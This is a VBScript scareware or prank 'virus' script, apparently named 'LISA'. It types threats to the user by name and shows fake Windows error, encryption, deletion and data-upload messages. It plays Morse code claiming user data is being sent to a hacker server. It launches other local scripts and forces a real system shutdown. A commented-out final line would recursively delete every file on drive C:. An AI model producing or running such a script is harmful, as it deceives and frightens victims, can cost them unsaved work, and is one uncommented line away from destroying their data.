Set objShell = WScript.CreateObject("WScript.Shell")
Set WshShell = WScript.CreateObject("WScript.Shell")
strName = WshShell.ExpandEnvironmentStrings("%USERNAME%")
WshShell.Run "notepad"
WScript.sleep 100
WshShell.sendkeys "h"
WScript.sleep 100
WshShell.sendkeys "e"
WScript.sleep 100
WshShell.sendkeys "l"
WScript.sleep 100
WshShell.sendkeys "l"
WScript.sleep 100
WshShell.sendkeys "o"
WScript.sleep 100
WshShell.sendkeys " "
WScript.sleep 100
WshShell.sendkeys "t"
WScript.sleep 100
WshShell.sendkeys "o"
WScript.sleep 100
WshShell.sendkeys "d"
WScript.sleep 100
WshShell.sendkeys "a"
WScript.sleep 100
WshShell.sendkeys "y"
WScript.sleep 100
WshShell.sendkeys " "
WScript.sleep 100
WshShell.sendkeys "i"
WScript.sleep 100
WshShell.sendkeys "m"
WScript.sleep 100
WshShell.sendkeys " "
WScript.sleep 100
WshShell.sendkeys "here"
WScript.sleep 100
WshShell.sendkeys " "
WScript.sleep 100
WshShell.sendkeys "To"
WScript.sleep 100
WshShell.sendkeys " "
WScript.sleep 100
WshShell.sendkeys "destory your computer"
WScript.sleep 100
WshShell.sendkeys " "
WScript.sleep 100
WshShell.sendkeys "good luck fixing the computer !"
WScript.sleep 5000
WshShell.Run "notepad"
WScript.sleep 100
WshShell.Run "notepad"
WScript.sleep 100
WshShell.Run "notepad"
WScript.sleep 100
WshShell.Run "cmd"
WScript.sleep 100
WshShell.sendkeys "tree C:\ /f /a"
objShell.SendKeys "{ENTER}"
' Run the other script
' "wscript.exe" is the Windows scripting host
' The triple quotes handle paths that might contain spaces
objShell.Run "wscript.exe ""C:\Users\NullProtocol\Desktop\LISA\Msgbox.vbs""", 1, False
Set oShell = WScript.CreateObject("WScript.Shell")
oShell.Run "C:\Users\NullProtocol\Desktop\LISA\Scary.bat", 1, True
' --- OPENING CMD ---
WshShell.Run "cmd"
WScript.sleep 500 

' Make sure CMD is the active window before typing
WshShell.AppActivate "cmd"
WScript.sleep 200

' Set CMD to look like a hacker screen (Green text on black)
wshshell.sendkeys "color 02"
WScript.sleep 100
wshshell.sendkeys "{ENTER}"
WScript.sleep 100

wshshell.sendkeys "title SYSTEM COMPROMISED"
WScript.sleep 100
wshshell.sendkeys "{ENTER}"
wshshell.sendkeys "cls"
WScript.sleep 100
wshshell.sendkeys "{ENTER}"
objShell.Run "wscript.exe ""C:\Users\NullProtocol\Desktop\LISA\Msgbox.vbs""", 1, False
' --- CREEPY TYPING ---
' Typing: "Are you scared, [Username]?"
Dim creepyText1
creepyText1 = "Are you scared, " & strName & "?"
For i = 1 To Len(creepyText1)
    WshShell.SendKeys Mid(creepyText1, i, 1)
    WScript.Sleep 150
Next

' Pop-up with a question mark
x = msgbox ("?",4)
wshshell.sendkeys "{ENTER}"
wshshell.sendkeys "cls"
wshshell.sendkeys "{ENTER}"

' Typing: "You Should Be"
Dim creepyText2
creepyText2 = "You Should Be"
For i = 1 To Len(creepyText2)
    WshShell.SendKeys Mid(creepyText2, i, 1)
    WScript.Sleep 150
Next

WScript.sleep 1000
WshShell.sendkeys "cls"
wshshell.sendkeys "{ENTER}"
wshshell.sendkeys "exit"
WScript.sleep 100
wshshell.sendkeys "{ENTER}"
WScript.sleep 400

' --- FAKE ERRORS ---
x = msgbox("Warning CRITICAL Error, Unable to locate directory C:/Windows/Drivers/Windows32",0+48,"Windows")
WScript.sleep 500
x = msgbox("Registry Error 402 Unable to locate file, Computer may be damaged",0+48,"Windows")

' --- THE DELETION SCARE ---
WshShell.Run "cmd"
WScript.sleep 500
WshShell.AppActivate "cmd"

' The "Wall of Text" fake encryption
longCmd = "echo "
For i = 1 to 50
    longCmd = longCmd & "ENCRYPTING_SYSTEM_DATA_0x800" & i & "_"
Next
wshshell.sendkeys longCmd
wshshell.sendkeys "{ENTER}"
WScript.sleep 1500

wshshell.sendkeys "cls"
wshshell.sendkeys "{ENTER}"

' Fake deletion commands
wshshell.sendkeys "echo Quickly deleting cookies..."
wshshell.sendkeys "{ENTER}"
WScript.sleep 1000

wshshell.sendkeys "echo Quickly deleting Users..."
wshshell.sendkeys "{ENTER}"
WScript.sleep 1000

wshshell.sendkeys "echo Quickly formatting drive 'C:'..."
wshshell.sendkeys "{ENTER}"
WScript.sleep 500

' --- THE INFINITE TREE ---
' This creates the "Matrix" scrolling effect through their files
wshshell.sendkeys "color 04" ' Changes text to red
wshshell.sendkeys "{ENTER}"
wshshell.sendkeys "tree C:\ /f /a"
wshshell.sendkeys "{ENTER}"

' Let the tree scroll for 4 seconds to scare them
WScript.sleep 4000 

' --- FINAL POP-UPS ---
x = msgbox ("Are you sure you want to permanently delete all folders, files, and subfolders in environment variable: '%ALLDATA%'?", 4+32, "C:\")
WScript.sleep 1000

x = msgbox ("Are you sure you want to permanently delete all folders, files, and subfolders in environment variable: '%ALLDATA%'?", 4+32, "D:\")
WScript.sleep 1000

x = msgbox ("Your files have been shared and are uploading to the server 'hackserver'. Do you want to stop the upload?", 4+32, "Windows Share Feature")
' Function to make the computer "read" Morse code strings
Sub SpeakMorse(morseString)
    Dim spokenMorse
    spokenMorse = morseString
    ' Replace characters so the voice engine speaks the symbols
    spokenMorse = Replace(spokenMorse, ".", " dot ")
    spokenMorse = Replace(spokenMorse, "-", " dash ")
    spokenMorse = Replace(spokenMorse, "/", " [pause] ") ' Slips in a tiny breath
    
    Set voice = CreateObject("SAPI.SpVoice")
    voice.Rate = 3 ' Speeding it up makes it sound more like a "transmission"
    voice.Speak spokenMorse
End Sub

' Usage in your script:
SpeakMorse "-.. . .-.. . - .. -. --. / -.-. ---... .-.-.- .-.-.- .-.-.- .-.-.- / -.--. . -.-. .... --- .-.-.- .- .--. .--. .-.. .. -.-. .- - .. --- -. .-.-.- ... .- -.-- .-.-.- -.-. --- -- .--. .-.. . - . .-.-.- ... ..- -.-. -.-. . ... ... ..-. ..- .-.."
' Close the scary CMD window at the end
WshShell.AppActivate "cmd"
wshshell.sendkeys "^c" ' Sends Ctrl+C to stop the tree command
WScript.sleep 100
wshshell.sendkeys "exit"
wshshell.sendkeys "{ENTER}"
objShell.Run "wscript.exe ""C:\Users\%USERNAME%\Desktop\LISA\Shutdown.bat""", 1, False
objShell.Run "shutdown /s /t 5 /c ""Windows have detected the lisa virus we have to shutdown your computer to secure it. Sorry!""", 0
WshShell.Run "cmd"
WScript.sleep 500
wshshell.sendkeys "... . -. -.. .. -. --. / ..- ... . .-. / -.. .- - .- .-.-.- .-.-.- .-.-.- / - --- / - .... . / .... .- -.-. -.- . .-. / ... . .-. ...- . .-. / .- - / .---- ----. ..--- .-.-.- ----. .---- .-.-.- ...-- ..--- .-.-.- -.... ..... .-.-.- -.... ....."
WScript.sleep 500
wshshell.sendkeys "-.-. --- -- .--. .-.. . - . / - .-. .- -. ..-. . .-. .. -. --. / ..-. .. .-.. . ..."
' ======================================================
' WARNING: THE FOLLOWING LINE IS DISABLED FOR SAFETY.
' UNCOMMENTING AND RUNNING THIS WILL ERASE YOUR DRIVE.
' DELETE 'objShell.Run "cmd /c del /f /q /s C:\*", 0, True in  AT YOUR OWN RISK.
' ======================================================
' objShell.Run "cmd /c del /f /q /s C:\*", 0, True